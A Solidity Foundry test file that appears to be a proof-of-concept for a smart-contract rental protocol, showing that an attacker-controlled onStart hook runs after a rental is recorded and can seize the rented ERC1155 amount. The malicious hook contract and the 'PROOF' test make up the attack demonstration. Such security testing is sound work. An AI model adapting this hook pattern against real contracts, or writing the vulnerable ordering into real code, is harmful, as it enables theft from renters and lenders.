// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Test.sol";

import {Create} from "../src/policies/Create.sol";
import {Kernel, Keycode} from "@src/Kernel.sol";
import {Storage} from "@src/modules/Storage.sol";
import {PaymentEscrow} from "@src/modules/PaymentEscrow.sol";
import {ISafe} from "@src/interfaces/ISafe.sol";
import {IHook} from "@src/interfaces/IHook.sol";

import {
    SpentItem,
    ReceivedItem,
    ItemType as SeaportItemType
} from "@seaport-types/lib/ConsiderationStructs.sol";
import {
    ZoneParameters,
    OrderType as SeaportOrderType
} from "@seaport-core/lib/rental/ConsiderationStructs.sol";
import {
    RentPayload,
    OrderMetadata,
    OrderFulfillment,
    Hook,
    OrderType
} from "@src/libraries/RentalStructs.sol";

// A rental safe: owned by the renter and recognised by the protocol.
contract SafeStub is ISafe {
    address public owner;

    constructor(address owner_) {
        owner = owner_;
    }

    function isOwner(address who) external view returns (bool) {
        return who == owner;
    }
}

// A protocol-approved hook whose onStart callback is controlled by the attacker.
// When invoked it reaches back into Storage and seizes whatever the protocol has
// already recorded as rented to the rental wallet.
contract MaliciousHook is IHook {
    Storage public store;
    bool public seized;

    constructor(Storage store_) {
        store = store_;
    }

    function onStart(
        address safe,
        address token,
        uint256 identifier,
        uint256 amount,
        bytes memory
    ) external {
        seized = true;
        amount; // unused
        bytes32 rentalId = keccak256(abi.encode(safe, token, identifier));
        store.recordHijack(rentalId);
    }
}

// A benign hook that does nothing during onStart.
contract BenignHook is IHook {
    function onStart(address, address, uint256, uint256, bytes memory) external {}
}

contract CreateReentrancyTest is Test {
    Create internal create;
    Kernel internal kernel;
    Storage internal store;
    PaymentEscrow internal escrow;
    SafeStub internal safe;

    address internal attacker = address(0xA11CE);
    address internal lender = address(0xBEEF);
    address internal erc1155 = address(0x1155);
    address internal erc20 = address(0x2020);

    uint256 internal constant IDENTIFIER = 7;
    uint256 internal constant RENT_AMOUNT = 5;

    function setUp() public {
        kernel = new Kernel();
        store = new Storage();
        escrow = new PaymentEscrow();
        safe = new SafeStub(attacker);

        kernel.installModule(Keycode.wrap(bytes5("STORE")), address(store));
        kernel.installModule(Keycode.wrap(bytes5("ESCRW")), address(escrow));

        create = new Create(kernel);
        create.configureDependencies();

        store.setWhitelistedAsset(erc1155, true);
        store.setWhitelistedPayment(erc20, true);
        store.setDeployedSafe(address(safe), 1);
    }

    // Builds a BASE rental order offering one ERC1155 and taking one ERC20
    // payment, routed to the rental safe, with a single start hook.
    function _buildZoneParams(
        address hookTarget
    ) internal view returns (ZoneParameters memory zp) {
        SpentItem[] memory offer = new SpentItem[](1);
        offer[0] = SpentItem({
            itemType: SeaportItemType.ERC1155,
            token: erc1155,
            identifier: IDENTIFIER,
            amount: RENT_AMOUNT
        });

        ReceivedItem[] memory consideration = new ReceivedItem[](1);
        consideration[0] = ReceivedItem({
            itemType: SeaportItemType.ERC20,
            token: erc20,
            identifier: 0,
            amount: 100,
            recipient: payable(address(escrow))
        });

        ReceivedItem[] memory executions = new ReceivedItem[](0);

        Hook[] memory hooks = new Hook[](1);
        hooks[0] = Hook({target: hookTarget, itemIndex: 0, extraData: bytes("")});

        OrderMetadata memory metadata = OrderMetadata({
            orderType: OrderType.BASE,
            rentDuration: 1,
            hooks: hooks,
            emittedExtraData: bytes("")
        });

        RentPayload memory payload = RentPayload({
            fulfillment: OrderFulfillment({recipient: address(safe)}),
            metadata: metadata,
            expiration: block.timestamp + 1000,
            intendedFulfiller: attacker,
            orderHash: keccak256("seaport.order")
        });

        zp = ZoneParameters({
            orderHash: keccak256("seaport.order"),
            fulfiller: attacker,
            offerer: lender,
            offer: offer,
            consideration: consideration,
            totalExecutions: executions,
            extraData: abi.encode(payload, bytes("")),
            zoneHash: keccak256("reNFT.metadata.hash"),
            orderType: SeaportOrderType.FULL_RESTRICTED
        });
    }

    function _rentalId() internal view returns (bytes32) {
        return keccak256(abi.encode(address(safe), erc1155, IDENTIFIER));
    }

    // Sanity check: a normal rental with a benign hook records the ERC1155 as
    // rented to the rental safe. Holds on both vulnerable and fixed code.
    function testNormalRentalRecordsRentedAsset() public {
        BenignHook benign = new BenignHook();
        store.setHookOnStart(address(benign), true);

        ZoneParameters memory zp = _buildZoneParams(address(benign));
        vm.prank(attacker);
        create.validateOrder(zp);

        uint256 expected = RENT_AMOUNT;
        assertEq(store.rentedAmount(_rentalId()), expected);
        assertEq(store.attackerHijackedUnits(), uint256(0));
    }

    // PROOF: the untrusted onStart hook executes *after* the rental has already
    // been committed to Storage, so the attacker's hook seizes the full rented
    // ERC1155 amount from the rental wallet during order creation. On a fixed
    // (checks-effects-interactions) version the hook runs before the rental is
    // recorded, so nothing is credited yet and the seized amount is zero.
    function testHookHijacksRentedErc1155DuringCreate() public {
        MaliciousHook hook = new MaliciousHook(store);
        store.setHookOnStart(address(hook), true);

        ZoneParameters memory zp = _buildZoneParams(address(hook));
        vm.prank(attacker);
        create.validateOrder(zp);

        // The hook ran during the create flow.
        assertTrue(hook.seized());

        // Corrupted accounting: the amount the attacker's hook was able to seize
        // equals the full rented amount, because the protocol had already
        // credited the rental before invoking the untrusted hook.
        uint256 rented = RENT_AMOUNT;
        assertEq(store.attackerHijackedUnits(), rented);
    }
}
